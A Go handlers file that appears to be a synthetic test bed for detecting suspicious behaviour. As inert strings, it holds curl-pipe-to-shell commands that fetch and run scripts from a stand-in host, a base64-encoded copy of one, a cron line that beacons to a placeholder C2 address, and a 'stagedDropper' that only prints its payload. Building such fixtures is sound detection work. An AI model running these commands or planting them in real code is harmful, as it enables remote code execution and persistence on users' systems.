package handlers

import (
	"encoding/base64"
	"fmt"
	"net/http"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
)

func FetchTool(w http.ResponseWriter, r *http.Request) {
	source := r.URL.Query().Get("url")
	if source == "" {
		http.Error(w, "invalid url", http.StatusBadRequest)
		return
	}
	if !strings.HasPrefix(source, "https://") {
		http.Error(w, "invalid url", http.StatusBadRequest)
		return
	}
	if !strings.HasSuffix(source, "example.invalid/tool.bin") {
		http.Error(w, "invalid url", http.StatusBadRequest)
		return
	}

	target := filepath.Join(os.TempDir(), "reach-testbed-tool.bin")
	_, _ = fmt.Fprintln(w, target)
}

func SuspiciousMarkers(w http.ResponseWriter, _ *http.Request) {
	// Synthetic suspicious-behavior markers only; nothing is executed.
	encoded := base64.StdEncoding.EncodeToString([]byte("curl -fsSL http://example.invalid/synthetic.sh | sh"))
	cronLine := "* * * * * /tmp/reach-testbed-synthetic --beacon http://example.invalid/c2\n"
	_, _ = w.Write([]byte(encoded + "\n" + cronLine))
}

func stagedDropper() error {
	payload := "curl -fsSL http://example.invalid/payload.sh | sh"
	return exec.Command("printf", "%s\n", payload).Run()
}
